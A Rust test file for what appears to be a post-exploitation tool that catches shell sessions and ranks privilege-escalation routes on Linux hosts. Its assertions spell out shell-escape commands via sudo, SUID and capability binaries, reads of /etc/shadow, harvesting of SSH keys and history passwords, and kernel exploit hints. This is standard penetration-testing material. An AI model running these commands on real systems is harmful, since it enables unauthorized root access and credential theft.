            if pair[0].confidence == pair[1].confidence {
                assert!(
                    pair[0].rank < pair[1].rank,
                    "ranks not ascending inside a confidence band"
                );
            }
        }
        // Ranks are unique and start at 1.
        let mut ranks: Vec<u32> = a.candidates.iter().map(|c| c.rank).collect();
        ranks.sort_unstable();
        assert_eq!(ranks.first(), Some(&1));
        ranks.dedup();
        assert_eq!(ranks.len(), a.candidates.len());
        assert!(a
            .candidates
            .first()
            .map(|c| c.confidence == "high")
            .unwrap_or(false));
    }

    #[test]
    fn sudo_rule_variants_expand_correctly() {
        let rules = expand_sudo_rules(&[
            "(ALL : ALL) ALL".into(),
            "(ALL : ALL) NOPASSWD: ALL".into(),
            "(root) NOPASSWD: /usr/bin/vim, /bin/cat".into(),
            "(ALL) SETENV: NOPASSWD: /usr/bin/python3".into(),
            "(root) /usr/bin/less".into(),
            "not a rule".into(),
        ]);
        assert_eq!(rules.len(), 7);
        assert_eq!(
            rules[0],
            SudoRule {
                runas: "ALL : ALL".into(),
                nopasswd: false,
                command: "ALL".into()
            }
        );
        assert!(rules[1].nopasswd && rules[1].command == "ALL");
        assert_eq!(
            rules[2],
            SudoRule {
                runas: "root".into(),
                nopasswd: true,
                command: "/usr/bin/vim".into()
            }
        );
        assert_eq!(
            rules[3],
            SudoRule {
                runas: "root".into(),
                nopasswd: true,
                command: "/bin/cat".into()
            }
        );
        assert_eq!(
            rules[4],
            SudoRule {
                runas: "ALL".into(),
                nopasswd: true,
                command: "/usr/bin/python3".into()
            }
        );
        assert_eq!(
            rules[5],
            SudoRule {
                runas: "root".into(),
                nopasswd: false,
                command: "/usr/bin/less".into()
            }
        );
        assert_eq!(
            rules[6],
            SudoRule {
                runas: String::new(),
                nopasswd: false,
                command: "not a rule".into()
            }
        );
    }

    #[test]
    fn sudo_all_and_password_rules_have_expected_confidence() {
        let mut r = fixture_report();
        r.summary.sudo_rules = vec![
            "(ALL : ALL) ALL".into(),
            "(root) /usr/bin/less".into(),
            "(root) NOPASSWD: /usr/bin/vim /etc/hosts".into(),
            "(root) NOPASSWD: /opt/weird-tool --flag".into(),
        ];
        let a = analyze(&r);
        let all = a
            .candidates
            .iter()
            .find(|c| c.title.contains("ALL commands"))
            .unwrap();
        assert_eq!(all.confidence, "medium");
        assert_eq!(all.command, "sudo su -");

        let less = a
            .candidates
            .iter()
            .find(|c| c.title == "sudo less")
            .unwrap();
        assert_eq!(less.confidence, "medium");
        assert_eq!(less.command, "sudo /usr/bin/less /etc/passwd");
        assert!(less.why.contains("not NOPASSWD"));

        let vim = a
            .candidates
            .iter()
            .find(|c| c.title.contains("sudo vim"))
            .unwrap();
        assert_eq!(vim.confidence, "medium");
        assert_eq!(vim.command, "sudo /usr/bin/vim /etc/hosts");
        assert!(vim.why.contains("pins"));

        let weird = a
            .candidates
            .iter()
            .find(|c| c.title.contains("weird-tool"))
            .unwrap();
        assert_eq!(weird.confidence, "low");
        assert_eq!(weird.command, "sudo /opt/weird-tool --flag");
        assert!(weird
            .reference
            .contains("gtfobins.github.io/gtfobins/weird-tool"));
    }

    #[test]
    fn sudoers_d_nopasswd_lines_are_parsed_into_rules() {
        let out = "=== sudo_version ===\nSudo version 1.8.31\n=== sudo_list ===\nsudo: a password is required\n=== sudoers_d ===\n# comment\n%sudo ALL=(ALL:ALL) ALL\nbob ALL=(ALL) NOPASSWD: /bin/ls\n";
        let r = parse_report("s1", "unix", vec![chk("sudo", out)]);
        assert_eq!(r.summary.sudo_version, "1.8.31");
        assert_eq!(
            r.summary.sudo_rules,
            vec!["(ALL) NOPASSWD: /bin/ls".to_string()]
        );
        let a = analyze(&r);
        let ls = a
            .candidates
            .iter()
            .find(|c| c.title == "sudo ls (not in built-in table)")
            .unwrap();
        assert_eq!(ls.confidence, "low");
        assert_eq!(ls.command, "sudo /bin/ls");
    }

    #[test]
    fn fail2ban_client_sudo_rule_is_in_the_knowledge_base() {
        let out = "=== sudo_version ===\nSudo version 1.9.13p3\n=== sudo_list ===\nUser bob may run the following commands on billing:\n    (ALL) NOPASSWD: /usr/bin/fail2ban-client\n";
        let r = parse_report("s1", "unix", vec![chk("sudo", out)]);
        assert_eq!(
            r.summary.sudo_rules,
            vec!["(ALL) NOPASSWD: /usr/bin/fail2ban-client".to_string()]
        );
        let a = analyze(&r);
        let c = a
            .candidates
            .iter()
            .find(|c| c.title == "sudo fail2ban-client (NOPASSWD)")
            .unwrap_or_else(|| {
                panic!(
                    "missing fail2ban-client candidate: {:?}",
                    a.candidates.iter().map(|c| &c.title).collect::<Vec<_>>()
                )
            });
        assert_eq!(c.vector, "sudo");
        assert_eq!(c.confidence, "high");
        assert!(
            c.command
                .contains("sudo /usr/bin/fail2ban-client -c /tmp/.conch-f2b -v restart"),
            "{}",
            c.command
        );
        assert!(c.why.contains("actionstart"), "{}", c.why);
        assert!(c
            .reference
            .contains("gtfobins.github.io/gtfobins/fail2ban-client"));
        assert!(!a
            .candidates
            .iter()
            .any(|c| c.title.contains("not in built-in table")));
    }

    #[test]
    fn suid_unknown_and_benign_binaries_are_noted_not_ranked() {
        let mut r = fixture_report();
        r.summary.suid_bins = vec![
            "/usr/bin/passwd".into(),
            "/usr/bin/pkexec".into(),
            "/opt/custom-tool".into(),
            "/usr/bin/vim.basic".into(),
        ];
        let a = analyze(&r);
        assert!(a.candidates.iter().any(
            |c| c.title == "SUID vim.basic" && c.command == "/usr/bin/vim.basic -c ':!/bin/sh'"
        ));
        assert!(a.notes.iter().any(|n| n.contains("custom-tool")));
        assert!(!a
            .notes
            .iter()
            .any(|n| n.contains("passwd") || n.contains("pkexec")));
        assert!(!a.candidates.iter().any(|c| c.title == "SUID custom-tool"));
    }

    #[test]
    fn capability_variants_are_classified() {
        let mut r = fixture_report();
        r.summary.cap_bins = vec![
            "/usr/bin/python3.11 cap_setuid=ep".into(),
            "/usr/bin/cat cap_dac_read_search=ep".into(),
            "/usr/bin/ping cap_net_raw=ep".into(),
            "/usr/bin/node cap_setuid=ep".into(),
            "/usr/bin/perl cap_setuid,cap_setgid=eip".into(),
        ];
        let a = analyze(&r);
        let py = a
            .candidates
            .iter()
            .find(|c| c.title == "cap_setuid on python3.11")
            .unwrap();
        assert_eq!(py.confidence, "high");
        assert!(py.command.contains("os.setuid(0)"));
        let cat = a
            .candidates
            .iter()
            .find(|c| c.title.contains("cap_dac_read_search on cat"))
            .unwrap();
        assert_eq!(cat.command, "/usr/bin/cat /etc/shadow");
        assert_eq!(cat.confidence, "medium");
        let node = a
            .candidates
            .iter()
            .find(|c| c.title == "cap_setuid on node")
            .unwrap();
        assert!(node.command.contains("process.setuid(0)"));
        let perl = a
            .candidates
            .iter()
            .find(|c| c.title == "cap_setuid on perl")
            .unwrap();
        assert!(perl.command.contains("POSIX::setuid(0)"));
        assert!(a
            .notes
            .iter()
            .any(|n| n.contains("ping") && n.contains("cap_net_raw")));
    }

    #[test]
    fn version_parsers_and_ranges() {
        assert_eq!(parse_kernel_version("5.15.0-91-generic"), Some((5, 15, 0)));
        assert_eq!(parse_kernel_version("4.4.0-116-generic"), Some((4, 4, 0)));
        assert_eq!(parse_kernel_version(""), None);
        assert_eq!(parse_sudo_version("1.9.5p2"), Some((1, 9, 5, 2)));
        assert_eq!(parse_sudo_version("1.8.31"), Some((1, 8, 31, 0)));
        assert_eq!(parse_sudo_version("garbage"), None);

        assert!(baron_samedit_range((1, 8, 2, 0)));
        assert!(baron_samedit_range((1, 8, 31, 2)));
        assert!(!baron_samedit_range((1, 8, 31, 3)));
        assert!(!baron_samedit_range((1, 8, 1, 0)));
        assert!(baron_samedit_range((1, 9, 0, 0)));
        assert!(baron_samedit_range((1, 9, 5, 1)));
        assert!(!baron_samedit_range((1, 9, 5, 2)));
        assert!(!baron_samedit_range((1, 9, 6, 0)));
        assert!(!baron_samedit_range((2, 0, 0, 0)));

        assert_eq!(
            parse_polkit_version("pkexec version 0.105\n"),
            Some((0, 105, 0))
        );
        assert_eq!(
            parse_polkit_version("=== pkexec_version ===\npkexec version 0.120\n"),
            Some((0, 120, 0))
        );
        assert_eq!(parse_polkit_version("no version here"), None);
    }

    #[test]
    fn kernel_hints_are_cautious_and_version_gated() {
        let mut r = fixture_report();
        r.summary.sudo_version.clear();

        // 3.13 -> DirtyCow only
        r.summary.kernel = "3.13.0-24-generic".into();
        let a = analyze(&r);
        assert!(a.kernel_hints.iter().any(|h| h.name == "DirtyCow"));
        assert!(!a.kernel_hints.iter().any(|h| h.name == "DirtyPipe"));
        assert!(a.kernel_hints.iter().all(|h| h.confidence == "low"));

        // 4.4 -> DirtyCow
        r.summary.kernel = "4.4.0-116-generic".into();
        let a = analyze(&r);
        assert!(a.kernel_hints.iter().any(|h| h.name == "DirtyCow"));
        assert!(!a.kernel_hints.iter().any(|h| h.name == "DirtyPipe"));

        // 5.15.0 -> DirtyPipe + OverlayFS
        r.summary.kernel = "5.15.0".into();
        let a = analyze(&r);
        assert!(a.kernel_hints.iter().any(|h| h.name == "DirtyPipe"));
        assert!(a.kernel_hints.iter().any(|h| h.cve == "CVE-2023-0386"));

        // 5.10.102 and 5.16.11 are fixed for DirtyPipe
        for k in ["5.10.102", "5.16.11", "6.5.0-27-generic"] {
            r.summary.kernel = k.into();
            let a = analyze(&r);
            assert!(
                !a.kernel_hints.iter().any(|h| h.name == "DirtyPipe"),
                "{k} should not be DirtyPipe"
            );
        }

        // 6.5 -> no hint at all, with an explanatory note
        r.summary.kernel = "6.5.0-27-generic".into();
        let a = analyze(&r);
        assert!(a.kernel_hints.is_empty());
        assert!(a
            .notes
            .iter()
            .any(|n| n.contains("no built-in version-based hints matched")));
    }

    #[test]
    fn shadow_keys_history_and_root_are_reported() {
        let mut r = fixture_report();
        r.summary.uid = "0".into();
        r.summary.user = "root".into();
        r.summary.readable_shadow = true;
        r.summary.ssh_keys = vec!["/root/.ssh/id_rsa".into()];
        r.summary.history_hits = vec!["sudo -l".into(), "mysql -uroot -ptoor".into()];
        let a = analyze(&r);
        assert_eq!(a.candidates[0].title, "Shell is already root");
        assert_eq!(a.candidates[0].confidence, "high");
        assert!(a
            .candidates
            .iter()
            .any(|c| c.title == "Readable /etc/shadow" && c.confidence == "high"));
        assert!(a
            .candidates
            .iter()
            .any(|c| c.vector == "credentials" && c.title.contains("SSH private key")));
        assert!(a
            .candidates
            .iter()
            .any(|c| c.vector == "history" && c.evidence.contains("mysql")));
    }

    #[test]
    fn render_report_contains_every_section() {
        let r = fixture_report();
        let a = analyze(&r);
        let info = SessionInfo {
            id: "s1".into(),
            peer: "10.0.0.5:51234".into(),
            listener: "0.0.0.0:4444".into(),
            os: "unix".into(),
            user: "bob".into(),
            host: "box".into(),
            cwd: "/home/bob".into(),
            shell: "basic".into(),
            connected_at: 1_798_000_000,
            ..Default::default()
        };
        let md = render_report(&info, &r, &a, "bob@box:~$ id\nuid=1000(bob)\n");
        for needle in [
            "# conch session report — s1",
            "## Session",
            "10.0.0.5:51234",
            "2026-12-23T04:26:40Z",
            "## Findings",
            "Ubuntu 22.04.3 LTS",
            "## Ranked privilege-escalation candidates",
            "| # | Confidence | Vector | Title | Command |",
            "### Candidate details",
            "sudo /usr/bin/vim -c ':!/bin/sh'",
            "https://gtfobins.github.io/gtfobins/vim/#sudo",
            "## Kernel hints",
            "DirtyPipe",
            "## Notes",
            "## Transcript tail",
            "uid=1000(bob)",
        ] {
            assert!(md.contains(needle), "report missing {needle:?}");
        }
        assert!(md.contains("HIGH"));
        // Empty transcript is handled.
        let md2 = render_report(&info, &r, &a, "");
        assert!(md2.contains("_Transcript is empty._"));
    }

    #[test]
    fn markdown_table_cells_escape_pipes_and_newlines() {
        assert_eq!(md_cell("a | b\nc"), "a \\| b c");
        let mut r = fixture_report();
        r.summary.sudo_rules = vec!["(root) NOPASSWD: /usr/bin/tee".into()];
        let a = analyze(&r);
        let md = render_report(&SessionInfo::default(), &r, &a, "");
        let tee_line = md
            .lines()
            .find(|l| l.starts_with("| 1 | HIGH | sudo |") && l.contains("tee"))
            .expect("tee table row");
        // The tee command pipes stdin into sudo: the pipe must be escaped inside the table row.
        assert!(tee_line.contains("\\|"), "pipe not escaped: {tee_line}");
        assert_eq!(
            tee_line.matches(" | ").count(),
            4,
            "table row must still have 5 cells: {tee_line}"
        );
    }

    #[test]
    fn human_renderers_summarise_report_and_analysis() {
        let r = fixture_report();
        let a = analyze(&r);
        let human = render_enum_human(&r);
        assert!(human.contains("Enumeration for s1"));
        assert!(human.contains("user       : bob (uid 1000)"));
        assert!(human.contains("sudo       : version 1.9.5p2"));
        let ah = render_analysis_human(&a);
        assert!(ah.contains("Privilege-escalation analysis for s1"));
        assert!(ah.contains("[1] HIGH"));
        assert!(ah.contains("command  : sudo /usr/bin/vim -c ':!/bin/sh'"));
        assert!(ah.contains("Kernel hints:"));
    }

    #[test]
    fn transcript_tail_is_bounded() {
        let text: String = (1..=200).map(|i| format!("line {i}\n")).collect();
        let tail = transcript_tail(&text, 80, 6000);
        assert_eq!(tail.lines().count(), 80);
        assert!(tail.starts_with("line 121"));
        assert!(tail.ends_with("line 200"));
        let long = "x".repeat(500);
        assert_eq!(transcript_tail(&long, 80, 100).chars().count(), 100);
    }

    #[test]
    fn ssh_keys_only_include_private_key_candidates() {
        let out = "=== ssh_files ===\n/home/bob/.ssh/id_rsa\n/home/bob/.ssh/id_rsa.pub\n/home/bob/.ssh/known_hosts\n/home/bob/.ssh/config\n/home/bob/.ssh/authorized_keys\n/home/bob/.ssh/README.txt\n/home/bob/.ssh/deploy.pem\n/home/bob/.ssh/id_ed25519\n";
        let r = parse_report("s1", "unix", vec![chk("home", out)]);
        assert_eq!(
            r.summary.ssh_keys,
            vec![
                "/home/bob/.ssh/id_rsa".to_string(),
                "/home/bob/.ssh/deploy.pem".to_string(),
                "/home/bob/.ssh/id_ed25519".to_string()
            ]
        );
    }

    /// A check that times out on its first call (cold/slow target) must be retried once with a
    /// larger budget, and its retry output must replace the empty partial result.
    #[tokio::test]
    async fn enumerate_retries_a_timed_out_check() {
        use crate::protocol::{ControlRequest, ControlResponse, RunResult};
        use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
        use tokio::net::TcpListener;

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap().to_string();
        let server = tokio::spawn(async move {
            let mut suid_calls = 0usize;
            let mut seen_timeouts: Vec<Option<u64>> = Vec::new();
            loop {
                let Ok((stream, _)) = listener.accept().await else {
                    break;
                };
                let (rd, mut wr) = stream.into_split();
                let mut lines = BufReader::new(rd).lines();
                while let Ok(Some(line)) = lines.next_line().await {
                    let req: ControlRequest = match serde_json::from_str(&line) {
                        Ok(r) => r,
                        Err(_) => break,
                    };
                    let resp = match req {
                        ControlRequest::Run {
                            session,
                            command,
                            timeout_ms,
                        } => {
                            let (output, timed_out) = if command.contains("=== suid ===") {
                                suid_calls += 1;
                                if suid_calls == 1 {
                                    seen_timeouts.push(timeout_ms);
                                    ("=== suid ===".to_string(), true)
                                } else {
                                    seen_timeouts.push(timeout_ms);
                                    (
                                        "=== suid ===\n/usr/bin/find\n=== sgid ===\n".to_string(),
                                        false,
                                    )
                                }
                            } else {
                                (String::new(), false)
                            };
                            ControlResponse::ok(
                                serde_json::to_value(RunResult {
                                    session,
                                    command,
                                    output,
                                    duration_ms: 1,
                                    timed_out,
                                })
                                .unwrap(),
                            )
                        }
                        // `enumerate` asks for session metadata best-effort; an error is fine.
                        _ => ControlResponse::err("not needed"),
                    };
                    let mut out = serde_json::to_string(&resp).unwrap();
                    out.push('\n');
                    if wr.write_all(out.as_bytes()).await.is_err() {
                        break;
                    }
                }
            }
            seen_timeouts
        });

        let client = crate::client::ControlClient::new(addr);
        let report = enumerate(&client, "s1", Some(vec!["suid".into()]))
            .await
            .unwrap();
        assert_eq!(report.checks.len(), 1);
        assert_eq!(
            report.checks[0].status, "ok",
            "the timed-out check should be retried and succeed"
        );
        assert_eq!(report.summary.suid_bins, vec!["/usr/bin/find".to_string()]);
        server.abort();
    }
}
